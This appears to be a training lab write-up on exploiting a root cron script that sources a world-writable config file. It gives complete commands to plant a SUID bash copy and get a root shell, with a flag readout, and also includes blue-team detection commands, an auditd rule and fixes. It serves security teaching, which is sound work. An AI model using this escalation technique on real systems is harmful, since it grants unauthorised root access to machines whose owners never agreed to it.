# C02 · Station B — Writable Sourced Config · ★★☆☆

> **Chapter:** [[Chapter-02-Overview]] · **Previous:** [[C02-Station-A-Writable-Cron-Script]] · **Next:** [[C02-Station-C-Writable-Drop-Dir]]
> **Host:** `hollow-backup-01` · **Target:** `/usr/local/sbin/backup-run.sh` (root cron)
> **In one line:** The script root runs is locked (`0755`), but it `source`s a world-writable config (`0666`) — and `source` doesn't *read* a config, it **runs** it as shell code.

> **Jargon kit — skim this once:**
> - **`source` / `.` (dot) command** — a bash builtin that reads a file and **executes every line as shell code** inside the current shell. Not a parser, not an import — an interpreter, in-process, with the current shell's privileges.
> - **Parser vs interpreter** — a parser reads text and turns it into data (`key=value` → a dictionary). An interpreter reads text and *runs* it. `source` is the second kind.
> - **Environment variable assignment** — a bash line like `SRC=/var/log` is itself a shell command (the "assignment command"). Looks like data on the page, behaves like code at runtime.

This is the station that catches new operators. `ls -la` the cron script, see `root:root 0755`, conclude "I can't edit this one," move on. The script is only half the story — what it **reads** is the other half, and `source` turns reading into executing.

---

## 1. Mission brief

OPERATOR — another scheduled task on `hollow-backup-01` runs root's `/usr/local/sbin/backup-run.sh` every minute. The binary itself is locked; its settings file is not. Intel says the script loads that settings file with `source`. `source` in bash isn't a parser — it's an interpreter. Treat the config as executable, and root will run whatever you write there on the next tick.

---

## 2. Recon

### 2.1 What runs, as whom?

```bash
labuser1@target-cron:~$ cat /etc/cron.d/rtr-backup
* * * * * root /usr/local/sbin/backup-run.sh
```

Every minute, as root. A system crontab line has six fields — `minute hour dom month dow user command`. All five time fields are `*` (every minute of every hour of every day), and the sixth field, `root`, is the critical detail: **this job runs as root**.

### 2.2 Can I touch the script?

```bash
labuser1@target-cron:~$ ls -la /usr/local/sbin/backup-run.sh
-rwxr-xr-x 1 root root  ... /usr/local/sbin/backup-run.sh
```

Mode `0755`. Owner (root) `rwx`, group `r-x`, other (you) `r-x`. You can read and execute, **not write**. Beginners stop here. Don't.

### 2.3 Read what the script *does*

```bash
labuser1@target-cron:~$ cat /usr/local/sbin/backup-run.sh
#!/bin/bash
# site backup -- settings live in /etc/rtr/backup.conf
. /etc/rtr/backup.conf
/usr/bin/tar czf "${DEST:-/opt/backups/logs.tgz}" "${SRC:-/var/log}" >/dev/null 2>&1
```

Four lines, two of them interesting:

| Piece | Meaning |
|---|---|
| `#!/bin/bash` | runs under bash — so `source` behaves as bash's full interpreter, not a trimmed POSIX subset |
| `. /etc/rtr/backup.conf` | **the hole** — the leading `.` is bash's short name for `source`; it reads the file and executes each line inside this shell |
| `tar czf "${DEST:-…}" "${SRC:-…}"` | uses the two variables the config sets, with `${VAR:-default}` fallbacks if they're missing |

Author's intent: "load two values, then tar." The mechanism they picked doesn't know about intent.

### 2.4 The config's perms and content

```bash
labuser1@target-cron:~$ ls -la /etc/rtr/backup.conf
-rw-rw-rw- 1 root root  ... /etc/rtr/backup.conf
```

Mode `0666` — owner `rw-`, group `rw-`, other (you) `rw-`. Root-owned, world-writable. Confirm the current contents so you know what the script normally sees:

```bash
labuser1@target-cron:~$ cat /etc/rtr/backup.conf
SRC=/var/log
DEST=/opt/backups/logs.tgz
```

Two assignments. Harmless-looking. To bash — to `source` — they are commands, as runnable as any other.

---

## 3. The flaw

**A root-owned, read-only script uses `source` on a world-writable config, and `source` executes every line of that file as shell code in the root process.**

---

## 4. The exploit — see it first

### The flow

```mermaid
flowchart LR
    A["<b>cron tick</b><br/>every minute, as root"] --> B["<b>root runs</b><br/>backup-run.sh<br/>(0755 — can't edit)"]
    B --> C["<b>bash reaches</b><br/>. /etc/rtr/backup.conf"]
    C --> D{"<b>source</b> opens the file<br/>runs every line<br/><b>as shell code</b>"}
    D -->|"lines 1-2<br/>(as intended)"| E["SRC=/var/log<br/>DEST=/opt/backups/logs.tgz"]
    D -->|"line 3<br/>(your append)"| F["<b>cp /bin/bash /tmp/rootbash</b><br/><b>chmod 6777 /tmp/rootbash</b><br/>runs as root"]
    F --> G["/tmp/rootbash<br/>SUID, owned by root"]
    G -->|"you run it"| H["/tmp/rootbash -p<br/><b>→ root shell</b>"]
    style D fill:#f39c12,stroke:#f1c40f,stroke-width:3px,color:#ffffff
    style F fill:#c0392b,stroke:#e74c3c,stroke-width:3px,color:#ffffff
    style H fill:#27ae60,stroke:#2ecc71,stroke-width:3px,color:#ffffff
```

### The surprise, side-by-side

```bash
# BEFORE — the config as the Dockerfile planted it
labuser1@target-cron:~$ cat /etc/rtr/backup.conf
SRC=/var/log
DEST=/opt/backups/logs.tgz
```

Root fires `backup-run.sh`, `source`s this file, sets two variables, tars `/var/log`. Perfectly normal.

```bash
# AFTER — one appended line
labuser1@target-cron:~$ cat /etc/rtr/backup.conf
SRC=/var/log
DEST=/opt/backups/logs.tgz
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
```

Root still fires `backup-run.sh`, still `source`s this file, still sets `SRC` and `DEST`, **then runs your line as root**, then tars `/var/log`. The backup still succeeds. The only side effect is a SUID bash in `/tmp`.

### One-line mechanic

`source` feeds the file's bytes into the same bash executor that runs your interactive shell. Every newline is a command boundary. `SRC=/var/log` is a command. `cp /bin/bash …` is a command. Bash can't tell them apart.

### Full commands

```bash
# Append (don't overwrite) the payload to the sourced config
echo 'cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash' >> /etc/rtr/backup.conf
```

Piece by piece:

| Piece | Why |
|---|---|
| `echo '…'` | prints the quoted string literally. Single quotes stop the shell from expanding `/bin/bash` or anything else **right now** — you want the string delivered to the file verbatim, to run later |
| `>>` | **append**-redirect. Not `>` (which truncates). Append keeps `SRC=` / `DEST=` intact so the backup still works and nothing obviously looks off |
| `cp /bin/bash /tmp/rootbash` | copies system bash to `/tmp` under a new name. The copy will be owned by whoever ran `cp` — and when the cron tick runs the config, that's root |
| `chmod 6777 /tmp/rootbash` | sets mode `6777`: SUID (`4000`) + SGID (`2000`) + `rwxrwxrwx`. The SUID bit is the point — a non-root user executing a SUID binary gets the file-owner's UID (root's) |

Verify the plant:

```bash
labuser1@target-cron:~$ cat /etc/rtr/backup.conf
SRC=/var/log
DEST=/opt/backups/logs.tgz
cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash
```

Wait for the tick and collect:

```bash
labuser1@target-cron:~$ date; sleep 65; ls -la /tmp/rootbash
-rwsrwsrwx 1 root root 1446024 ... /tmp/rootbash
```

The `s` in positions 4 and 7 is SUID and SGID. Trigger your root shell:

```bash
labuser1@target-cron:~$ /tmp/rootbash -p
rootbash-5.2# id
uid=1001(labuser1) gid=1001(labuser1) euid=0(root) egid=0(root) groups=0(root),1001(labuser1)
rootbash-5.2# cat /root/flag.txt
R2R{cr0n_runs_what_you_can_wr1te_m1nd_the_perms}
```

`-p` is non-negotiable — without it bash notices `euid != uid` and demotes `euid` back to `1000`. Deep-dive in [[C02-Station-A-Writable-Cron-Script]] §4.

---

## 5. Why it works

**One-line mechanic:** `source` is an **interpreter**, not a parser. It runs the sourced file's lines as shell code in the current process. If you can write the file, you can write code the sourcing process runs with its own privileges.

- `.` (the dot command) is the POSIX short form of `source`. Same behaviour, three fewer characters.
- A bare `SRC=/var/log` line is still a shell command — it's the *variable-assignment* command, one of bash's built-in command types. `cp …` is an *external* command. Both go through the same line-by-line executor; the shell has no way to say "only assignments here, please."
- The sourcing shell inherits all side effects of the sourced file — new variables **and** anything those lines did. If one of them wrote a file, the file was written by whoever invoked `source`. Here: root.
- The backup still finishes successfully. `tar czf …` runs after the payload, so `/opt/backups/logs.tgz` is created on schedule and the cron log stays green. A tired admin sees nothing wrong.

### Timeline

| T | Who | What |
|:-:|---|---|
| 0 | labuser1 | `echo '…' >> /etc/rtr/backup.conf` — config now carries the payload |
| 0–60s | cron (as root) | sleeps until the next minute boundary |
| 60s | root/cron | fires `backup-run.sh` |
| 60s | root/bash | reaches `. /etc/rtr/backup.conf` |
| 60s | root/bash | runs line 1: `SRC=/var/log` |
| 60s | root/bash | runs line 2: `DEST=/opt/backups/logs.tgz` |
| 60s | root/bash | runs line 3: `cp /bin/bash /tmp/rootbash && chmod 6777 /tmp/rootbash` ← **payload runs as root** |
| 60s | root/bash | runs `tar czf …` — backup completes normally |
| 61s | labuser1 | `/tmp/rootbash -p; cat /root/flag.txt` → `R2R{…}` |

---

## 6. Pitfalls

1. **`>` instead of `>>`.** A single `>` truncates the config. The backup still works (the `${VAR:-default}` fallbacks catch the now-empty `SRC` / `DEST`) and the payload still fires (so you still get root), but any admin running `diff` against a known-good copy immediately sees the config was clobbered. Append with `>>`.
2. **`printf` without a newline.** `printf 'cp …'` glues your payload to the previous line: `DEST=/opt/backups/logs.tgzcp /bin/bash …`. Bash parses that as *one* long command — a filename that doesn't exist — and silently fails. `echo` adds the newline for you. If you must use `printf`, end the format string with `\n`.
3. **Stale `/tmp/rootbash` from a previous station.** If you solved [[C02-Station-A-Writable-Cron-Script]] first, `/tmp/rootbash` already exists. `cp` happily overwrites, so that's fine. The real trap: debug noise left `/tmp/rootbash` as a **directory** (e.g. you ran `mkdir /tmp/rootbash` while testing). `cp /bin/bash /tmp/rootbash` then drops bash *inside* that directory as `/tmp/rootbash/bash`, and `chmod 6777` SUIDs the directory — which Linux ignores. `ls -la /tmp/rootbash`; if it's `drwx…`, `rm -rf` and retry.
4. **The tick never fired.** Containers can drift; `date` disagrees with the host. Right after `docker compose up`, cron also takes a beat to settle. Wait two ticks, not one, if a run looks skipped.
5. **Reading only the script's mode and leaving.** The whole point of this station. `0755 root:root` on the script means nothing if the files it *reads* are writable. Before closing a privileged script as "locked," read every file it `source`s, `eval`s, reads with `.`, pulls in via `~/.bashrc`, or redirects from — and check **their** perms.

---

## 7. Blue team: detect

**Find scripts under cron (or privileged paths) that source another file:**

```bash
grep -RnE '^[[:space:]]*(source|\.)[[:space:]]+/' \
     /etc/cron.* /etc/crontab /usr/local/sbin /opt 2>/dev/null
```

The regex matches lines that start (after optional whitespace) with either `source ` or `. /` — a literal dot followed by a space and a slash, so it doesn't also match `../something`. Each hit tells you a privileged script **and the file it trusts**.

**Then audit every sourced file's permissions:**

```bash
find /etc -perm -0002 -type f 2>/dev/null
```

- `-perm -0002` — the leading `-` means "at least these bits set." `0002` is the world-write bit.
- `-type f` — regular files only.
- `2>/dev/null` — drop the "permission denied" noise from directories you can't stat.

A world-writable file under `/etc` is almost always a bug. Cross-reference the `grep` (what gets sourced) with the `find` (what's writable). Any overlap is this exact vulnerability.

**Runtime — auditd on the sourced file:**

```
-w /etc/rtr/backup.conf -p wa -k sourced_conf_write
```

- `-w` watches a path.
- `-p wa` fires on **w**rite and **a**ttribute change.
- `-k` tags events for `ausearch -k sourced_conf_write`.

Generalise to every config a root cron sources: `/etc/rtr/*.conf`, every `.env` in `/opt/*`, every `~root/.*rc` a cron'd shell might read.

---

## 8. Blue team: fix

**Immediate — lock the config:**

```bash
chown root:root /etc/rtr/backup.conf
chmod 0644 /etc/rtr/backup.conf
```

`0644` = owner `rw`, group `r`, other `r`. Readable by anyone who might debug it, writable only by root.

Check the parent directory too:

```bash
chown root:root /etc/rtr
chmod 0755 /etc/rtr
```

**Structural — stop sourcing configs for values. Parse them.** A config should be data, not code. Swap `. /etc/rtr/backup.conf` for a real parser:

```bash
SRC=$(awk  -F= '/^SRC=/  { print $2 }' /etc/rtr/backup.conf)
DEST=$(awk -F= '/^DEST=/ { print $2 }' /etc/rtr/backup.conf)
```

`awk -F=` splits each line on `=`; the pattern restricts matches to lines that start with `SRC=` or `DEST=`; `{ print $2 }` emits the value. There is no shell execution anywhere — `awk` is its own language. Even if an attacker regains write access to the config and plants `cp /bin/bash …`, that line doesn't match the regex and is ignored.

Same bug class lives anywhere a privileged shell sources a writable file: `~root/.bashrc`, `~root/.profile`, `/etc/profile.d/*.sh`, shell init read on sudo logins. Audit them with the same `grep`/`find` pair.

---

## 9. What you learned

- **`source` runs code.** `.` is its short name. Every file a privileged shell `source`s is a privilege boundary — not because of its contents, but because of the mechanism that loads it. If users can write it, users can run code as the sourcer.
- **The trust boundary is the whole chain, not the entry point.** A locked-down `0755 root:root` script means nothing if it reads a `0666` config. "I can't edit the script" is the beginner's checkpoint — keep going. Read what the file reads, what it executes by bare name, where it looks for inputs. See also [[C02-Station-C-Writable-Drop-Dir]] (where a directory is the writable thing) and [[C02-Station-D-Cron-PATH-Hijack]] (where `PATH` is).
- **Prefer parse over source.** `awk`, `grep`, `jq`, a real config format (ini/json/yaml) — any of these turn data back into data. Sourcing is *convenient*; parsing is *safe*.
- **The payload is universal, the vehicle is per-station.** `rootbash` + `-p` ends every station in Chapter 02. What changes is *where* you put the write. See [[C02-Station-A-Writable-Cron-Script]] for the deep dive on the SUID-bash primitive.

Carry forward: before calling any privileged script "locked," run `grep -nE 'source|^[[:space:]]*\.'` over it and `ls -la` every file it names.
